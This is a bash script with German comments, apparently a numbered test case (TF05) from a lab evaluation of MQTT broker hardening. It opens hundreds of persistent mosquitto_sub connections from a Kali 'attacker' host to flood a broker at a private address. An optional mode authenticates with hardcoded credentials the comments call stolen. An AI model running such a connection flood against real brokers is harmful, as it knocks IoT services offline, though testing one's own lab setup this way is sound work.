#!/usr/bin/env bash
# TF05 - Angreifer (Kali .20): N dauerhafte MQTT-Verbindungen öffnen, HOLD Sekunden halten, dann trennen.
# Aufruf: tf05_flood.sh [N=300] [HOLD=60] [311|5] [base|hard]
N=${1:-300}; HOLD=${2:-60}; V=${3:-311}; MODE=${4:-base}
OPT=(-h 192.168.56.40)
[ "$V" = 5 ] && OPT+=(-V 5)                      # ohne -V: MQTT 3.1.1
# gehärtet: gestohlene Zugangsdaten von sensor02 (Szenario aus TF04)
[ "$MODE" = hard ] && OPT+=(-p 8883 --cafile /vagrant/mqtt-hardening/ca.crt -u sensor02 -P Sens0rPass02)
ulimit -n 65535 2>/dev/null
echo "FLOOD-START $(date -u +%T)"
for i in $(seq 1 "$N"); do mosquitto_sub "${OPT[@]}" -t "flood/$i" >/dev/null 2>&1 & done
sleep "$HOLD"; echo "aktiv: $(pgrep -c mosquitto_sub)"; pkill mosquitto_sub
echo "FLOOD-ENDE $(date -u +%T)"
